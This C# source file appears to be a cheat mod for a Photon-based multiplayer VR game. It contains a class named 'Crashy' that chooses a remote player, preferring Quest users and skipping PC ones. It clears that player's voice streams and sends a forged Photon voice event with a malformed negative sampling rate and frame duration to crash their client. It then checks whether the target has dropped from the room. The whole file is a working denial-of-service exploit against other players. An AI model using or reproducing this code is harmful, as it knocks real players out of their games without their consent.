using System;
using System.Collections;
using System.Collections.Generic;
using System.Linq;
using System.Reflection;
using ExitGames.Client.Photon;
using Photon.Pun;
using Photon.Realtime;
using Photon.Voice;
using Photon.Voice.PUN;
using Photon.Voice.Unity;
using UnityEngine;
using Random = UnityEngine.Random;

namespace hamburbur.Mods.OP.Crash;

public class Crashy
{
    public int   Bitrate         = 20000;
    public int   Channels        = 1;
    public float CheckInterval   = 10f;
    public int   FrameDurationUs = -1000000;
    
    public bool   done;
    public bool   RunOutRoom        = false;
    public int    TargetGameActor;
    public int    TargetVoiceActor;
    public string TargetVoiceUserId = "";

    private int   localViewId;
    private float next;
    private int   phase;

    private PhotonVoiceNetwork pv;
    private Recorder           recorder;
    private bool               recorderStopped;
    private bool               recorderWasRecording;
    public  bool               RestoreVoiceWhenDone = true;

    public int SamplingRate = -1073741816;

    private float start;

    public float StartDelay          = 0.7f;
    public bool  StopLocalVoiceFirst = true;

    private bool   targetIsPc;
    private string targetPlatform = "";
    public  float  TimeoutSeconds = 45f;
    private int    voiceBase;
    private bool   voiceRestored;
    public static bool CanCrash(string platform)
    {
        if (string.IsNullOrEmpty(platform)) return true;
        string p = platform.ToLowerInvariant();

        return !(p.Contains("steam") || p.Contains("pc"));
    }

    public static bool CanCrash(Player player)
    {
        if (player == null) return false;
        object platform = null;
        try
        {
            if (player.CustomProperties != null && player.CustomProperties.ContainsKey("platform"))
                platform = player.CustomProperties["platform"];
        }
        catch { }

        return CanCrash(platform != null ? platform.ToString() : "");
    }

    public void Execute()
    {
        start                = Time.time;
        next                 = 0f;
        phase                = 0;
        voiceRestored        = false;
        recorderStopped      = false;
        recorderWasRecording = false;
        localViewId          = 0;
        TargetVoiceActor     = 0;
        TargetGameActor      = 0;
        voiceBase            = 220 + Random.Range(0, 16);
        done                 = false;

        if (RunOutRoom || PhotonNetwork.CurrentRoom == null)
        {
            done = true;

            return;
        }

        pv = PhotonVoiceNetwork.Instance;
        if (pv == null || pv.Client is not { State: ClientState.Joined, } || pv.Client.CurrentRoom == null || !ResolveTargets() || !RefreshLocalView() || TargetGameActor > 0 && PhotonNetwork.CurrentRoom.GetPlayer(TargetGameActor) == null || targetIsPc)
        {
            done = true;

            return;
        }

        int  samples   = (int)(SamplingRate * (long)FrameDurationUs / 1000000L);
        int  frameSize = samples         * Channels;
        long perArray  = (long)frameSize * 4;

        if (StopLocalVoiceFirst) StopRecorder();

        byte[] ids                                  = new byte[256];
        for (int i = 0; i < ids.Length; i++) ids[i] = (byte)i;
        bool ok                                     = Clear(TargetVoiceActor, ids);

        phase = 1;
        next  = Time.time + StartDelay;
    }

    public void Update()
    {
        if (done) return;

        if (Time.time - start > TimeoutSeconds)
        {
            Finish(false);

            return;
        }

        if (Time.time < next) return;

        if (phase == 1)
        {
            if (!TargetPresent())
            {
                Finish(false);

                return;
            }

            byte voiceId = (byte)(voiceBase + 0);
            bool ok = SendInfo(TargetVoiceActor, voiceId,  localViewId,
                    SamplingRate,                Channels, FrameDurationUs, Bitrate);

            phase = 2;
            next  = Time.time + CheckInterval;

            return;
        }

        if (phase == 2)
        {
            bool present = TargetPresent();
            if (!present)
            {
                Finish(true);

                return;
            }

            phase = 3;
            next  = Time.time + CheckInterval;

            return;
        }

        if (phase == 3)
        {
            bool present = TargetPresent();
            Finish(!present);

            return;
        }

        if (phase == 90)
        {
            DoFullRestore();
            phase = 91;
            next  = Time.time + 0.2f;

            return;
        }

        if (phase == 91)
        {
            done = true;
        }
    }

    private void Finish(bool targetGone)
    {
        if (RestoreVoiceWhenDone)
        {
            phase = 90;
            next  = Time.time + 0.6f;

            return;
        }

        voiceRestored = true;
        done          = true;
    }

    private bool ResolveTargets()
    {
        TargetGameActor = TargetGameActor;
        if (TargetGameActor <= 0)
        {
            foreach (Player p in PhotonNetwork.CurrentRoom.Players.Values)
            {
                if (p.IsLocal) continue;
                object plat = null;
                string ps   = "";
                try
                {
                    if (p.CustomProperties != null && p.CustomProperties.ContainsKey("platform"))
                        plat = p.CustomProperties["platform"];

                    ps = plat != null ? plat.ToString() : "";
                }
                catch
                {
                    // ignored
                }

                if (ps.ToLowerInvariant().Contains("quest"))
                {
                    TargetGameActor = p.ActorNumber;

                    break;
                }

                if (TargetGameActor <= 0) TargetGameActor = p.ActorNumber;
            }
        }

        if (TargetGameActor <= 0)
        {
            return false;
        }

        targetPlatform = "";
        targetIsPc     = false;
        try
        {
            Player tp = PhotonNetwork.CurrentRoom.GetPlayer(TargetGameActor);
            if (tp != null && tp.CustomProperties != null && tp.CustomProperties.ContainsKey("platform"))
                targetPlatform = tp.CustomProperties["platform"]?.ToString() ?? "";

            targetIsPc = !CanCrash(targetPlatform);
        }
        catch { }

        int localVoice = pv.Client.LocalPlayer?.ActorNumber ?? -1;
        TargetVoiceActor = TargetVoiceActor;
        if (TargetVoiceActor <= 0)
        {
            foreach (Player p in pv.Client.CurrentRoom.Players.Values.Where(p => p.ActorNumber != localVoice).Where(p => string.IsNullOrEmpty(TargetVoiceUserId) || p.UserId == TargetVoiceUserId))
            {
                TargetVoiceActor = p.ActorNumber;

                break;
            }
        }

        if (TargetVoiceActor > 0)
            return TargetVoiceActor > 0;

        {
            foreach (Player p in pv.Client.CurrentRoom.Players.Values.Where(p => p.ActorNumber != localVoice))
            {
                TargetVoiceActor = p.ActorNumber;

                break;
            }
        }

        return TargetVoiceActor > 0;

    }

    private bool RefreshLocalView()
    {
        try
        {
            PhotonVoiceView voice = VRRigCache.Instance.localRig.Voice;

            if (voice == null) return false;
            PhotonView view = voice.GetComponent<PhotonView>();

            if (view       == null || view.ViewID            <= 0) return false;
            if (view.Owner == null || view.Owner.ActorNumber != PhotonNetwork.LocalPlayer.ActorNumber) return false;
            localViewId = view.ViewID;

            return true;
        }
        catch (Exception e)
        {
            return false;
        }
    }

    private bool TargetPresent()
    {
        try
        {
            if (PhotonNetwork.CurrentRoom == null) return false;
            Player p = PhotonNetwork.CurrentRoom.GetPlayer(TargetGameActor);

            return p != null && !p.IsInactive;
        }
        catch { return false; }
    }

    private void StopRecorder()
    {
        try
        {
            recorder = pv.PrimaryRecorder;

            if (recorder == null) return;
            recorderWasRecording = recorder.IsRecording;
            recorder.AutoStart   = false;
            if (recorder.IsRecording) recorder.StopRecording();
            recorderStopped = true;
        }
        catch
        {
            // ignored
        }
    }

    public void RestoreVoice()
    {
        if (voiceRestored) return;
        voiceRestored = true;
        try
        {
            if (!recorderStopped || recorder == null)
                return;

            recorder.AutoStart = true;
            if (!recorder.IsRecording) recorder.StartRecording();
        }
        catch
        {
            // ignored
        }
    }

    private void DoFullRestore()
    {
        if (voiceRestored) return;
        voiceRestored = true;

        try
        {
            if (recorder != null)
            {
                recorder.AutoStart = true;
                if (!recorder.IsRecording) recorder.StartRecording();
            }
        }
        catch { }

        if (!TargetPresent())
        {

            return;
        }

        byte[] ids                                  = new byte[256];
        for (int i = 0; i < ids.Length; i++) ids[i] = (byte)i;
        Clear(TargetVoiceActor, ids);

        byte      realId   = 0;
        VoiceInfo realInfo = default;
        byte      realEv   = 0;
        bool      have     = false;
        try
        {
            FieldInfo   field = typeof(VoiceClient).GetField("localVoices", BindingFlags.NonPublic | BindingFlags.Instance);
            IDictionary dict  = field != null ? field.GetValue(pv.Client.VoiceClient) as IDictionary : null;
            if (dict != null)
            {
                foreach (object key in dict.Keys)
                {
                    object lv = dict[key];
                    Type   t  = lv.GetType();
                    realId   = (byte)t.GetProperty("ID").GetValue(lv, null);
                    realInfo = (VoiceInfo)t.GetProperty("Info").GetValue(lv, null);
                    realEv   = (byte)t.GetProperty("EvNumber").GetValue(lv, null);
                    have     = true;

                    break;
                }
            }
        }
        catch (Exception e) { }

        if (!have)
        {

            return;
        }

        int ud = realInfo.UserData is int data ? data : localViewId;
        bool ok = SendInfo(TargetVoiceActor, realId,            ud,
                realInfo.SamplingRate,       realInfo.Channels, realInfo.FrameDurationUs,
                realInfo.Bitrate,            realEv);

    }

    private bool Clear(int actor, byte[] ids)
    {
        try
        {
            object[] content = [(byte)0, (byte)2, ids,];

            return pv.Client.OpRaiseEvent(202, content,
                    new RaiseEventOptions { TargetActors = [actor,], },
                    SendOptions.SendReliable);
        }
        catch (Exception e)
        {

            return false;
        }
    }

    private bool SendInfo(int actor, byte voiceId, int viewId, int sr, int channels, int fdUs, int bitrate) => SendInfo(actor, voiceId, viewId, sr, channels, fdUs, bitrate, 0);

    private bool SendInfo(int actor, byte voiceId, int viewId, int sr, int channels, int fdUs, int bitrate, byte evNumber)
    {
        try
        {
            Dictionary<byte, object> d = new()
            {
                    [1] = voiceId,
                    [12] = Codec.AudioOpus,
                    [2] = sr,
                    [3] = channels,
                    [4] = fdUs,
                    [5] = bitrate,
                    [6] = 0,
                    [7] = 0,
                    [8] = 0,
                    [9] = 0,
                    [10] = viewId,
                    [11] = evNumber,
            };

            object[] content = [(byte)0, (byte)1, new object[] { d, },];

            return pv.Client.OpRaiseEvent(202, content,
                    new RaiseEventOptions { TargetActors = [actor,], },
                    SendOptions.SendReliable);
        }
        catch (Exception e)
        {
            return false;
        }
    }
}